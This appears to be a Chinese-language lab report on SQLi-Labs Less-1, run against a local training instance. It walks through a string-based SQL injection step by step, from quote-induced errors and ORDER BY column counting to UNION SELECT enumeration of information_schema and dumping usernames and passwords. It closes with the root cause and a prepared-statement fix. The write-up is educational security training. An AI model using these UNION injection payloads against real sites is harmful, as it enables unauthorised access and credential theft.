---
layout: writeup
tags: [sqli-labs, SQL注入]
title: "SQLi-Labs Lab Report - Less-1"
date: 2026-11-30
completed: true
module: "SQL注入"
sqli_lab: "less-1"
deployment: "local"
environment_status: "verified"
---

# SQLi-Labs Lab - Less-1

## 实验模块

模块：SQL注入

场景：GET - Error Based - Single Quotes - String

## 漏洞场景

题目名称：Less-1；平台：SQLi-Labs；方向：Web。

本题通过 GET 参数 <code>id</code> 接收用户输入。输入内容被放进 SQL 查询的单引号中，并且没有使用参数绑定，因此存在字符型 SQL 注入漏洞。

## 测试过程

1. 进入 Less-1 后，页面提示“Please input the ID as parameter with numeric value”。在浏览器地址栏输入 <code>/Less-1/?id=1</code>，页面正常返回用户名和密码，说明 <code>id</code> 参数参与了数据库查询。

2. 将参数修改为 <code>id=1'</code>，页面出现 MySQL SQL syntax error。新增的单引号破坏了原 SQL 语句的字符串边界，初步判断 <code>id</code> 是单引号字符型注入点。

3. 输入 <code>id=1'--+</code> 后页面恢复正常。MySQL 会将 <code>--+</code> 解析为注释符，其中加号在 URL 参数中会被转换为空格，因此原查询后面的单引号和 LIMIT 语句被注释。

4. 使用 ORDER BY 判断原查询的列数。ORDER BY 1、ORDER BY 2 和 ORDER BY 3 均正常，ORDER BY 4 出现错误，因此确认原查询共有 3 列。

~~~text
?id=1' ORDER BY 1--+
?id=1' ORDER BY 2--+
?id=1' ORDER BY 3--+
?id=1' ORDER BY 4--+
~~~

5. 输入 <code>id=-1' UNION SELECT 1,2,3--+</code> 判断回显位置。页面显示数字 2 和 3，说明联合查询的第 2、3 列可以显示在页面中。使用不存在的 <code>id=-1</code>，可以避免原查询结果覆盖联合查询结果。

~~~text
?id=-1' UNION SELECT 1,2,3--+
~~~

6. 将第 2、3 列替换为 <code>database()</code> 和 <code>version()</code>，页面返回当前数据库名和 MySQL 版本。实际确认当前数据库名为 <code>security</code>。

~~~text
?id=-1' UNION SELECT 1,database(),version()--+
~~~

7. 查询 <code>information_schema.tables</code>，并使用 <code>group_concat()</code> 将多个表名合并显示。页面返回 emails、referers、uagents 和 users 等表名。

~~~text
?id=-1' UNION SELECT 1,group_concat(table_name),3 FROM information_schema.tables WHERE table_schema=database()--+
~~~

8. 查询 <code>information_schema.columns</code>，获取 users 表的字段。页面返回 id、username 和 password，确认 users 表保存了用户名和密码信息。

~~~text
?id=-1' UNION SELECT 1,group_concat(column_name),3 FROM information_schema.columns WHERE table_schema=database() AND table_name='users'--+
~~~

9. 查询 users 表中的 username 和 password 字段。使用 <code>0x3a</code> 作为冒号的十六进制表示，将每组用户名和密码连接为“用户名:密码”的形式。页面成功返回多组用户数据，完成本关。

~~~text
?id=-1' UNION SELECT 1,group_concat(username,0x3a,password),3 FROM users--+
~~~

## 其他观察

GET 参数需要添加在地址栏原地址的末尾。例如，正常请求的完整地址为：

~~~text
http://127.0.0.1/sqli-labs/Less-1/?id=1
~~~

MySQL 的双短横线注释符后面必须存在空格。URL 中的加号会被服务器解析为空格，因此本题使用 <code>--+</code> 注释原查询后面的内容。

如果直接在地址栏输入 <code>#</code>，浏览器可能将其识别为页面片段，不会发送给服务器。需要使用井号作为 SQL 注释符时，应将其编码为 <code>%23</code>。

SQLi-Labs 不会显示单独的“通关成功”提示。本题成功获取 users 表中的用户名和密码后，即可认为完成 Less-1。

## 分析与解答

### 1. 为什么输入单引号后会出现 SQL 语法错误？

后端将 id 放在 SQL 语句的一对单引号中。输入额外的单引号会提前结束字符串，使剩余内容无法组成合法 SQL，因此数据库返回语法错误。

### 2. 为什么要使用 ORDER BY 判断列数？

UNION 两侧的查询必须具有相同的列数。ORDER BY 3 正常而 ORDER BY 4 报错，说明原查询只有 3 列，因此后续应构造 <code>UNION SELECT 1,2,3</code>。

### 3. 为什么联合查询时使用 id=-1？

数据库中通常不存在 <code>id=-1</code> 的用户，原查询不会返回记录。这样页面就会显示 UNION 后面构造的数据，便于判断回显位置和读取数据库信息。

### 4. information_schema 有什么作用？

information_schema 是 MySQL 自带的系统数据库，其中保存数据库、数据表和字段的结构信息。tables 表可用于查询表名，columns 表可用于查询字段名。

### 5. group_concat() 有什么作用？

普通查询可能返回多行数据，而页面通常只显示一行。group_concat() 可以将多行结果合并为一个字符串，使表名、字段名或用户数据一次显示在页面中。

## 漏洞原理与修复思路

本题后端查询可以还原为：

~~~sql
SELECT * FROM users WHERE id='$id' LIMIT 0,1;
~~~

核心数据流是 <code>$_GET['id'] → $id → id='$id'</code>。用户输入被直接拼接进 SQL 字符串，没有进行参数绑定，因此单引号、UNION 和其他 SQL 关键字会被数据库解释为查询结构。

修复时应使用预处理语句，将 id 绑定为整数参数，同时对输入进行类型和范围校验。生产环境还应关闭数据库错误回显，并为网站配置低权限数据库账户。

~~~php
$stmt = $mysqli->prepare(
    "SELECT id, username, password FROM users WHERE id = ? LIMIT 1"
);
$stmt->bind_param("i", $id);
$stmt->execute();
~~~

## 学习总结

本次靶场实验主要学习了：

1. 通过正常查询和单引号报错判断字符型 SQL 注入点。
2. 使用注释符闭合原查询，并通过 ORDER BY 判断查询列数。
3. 使用 UNION SELECT 判断页面回显位置。
4. 通过 information_schema 获取数据库的表名和字段名。
5. 使用 group_concat() 合并并显示多行查询结果。
6. SQL 注入的根本原因是将用户输入直接拼接进 SQL，修复重点是预处理语句和参数绑定。
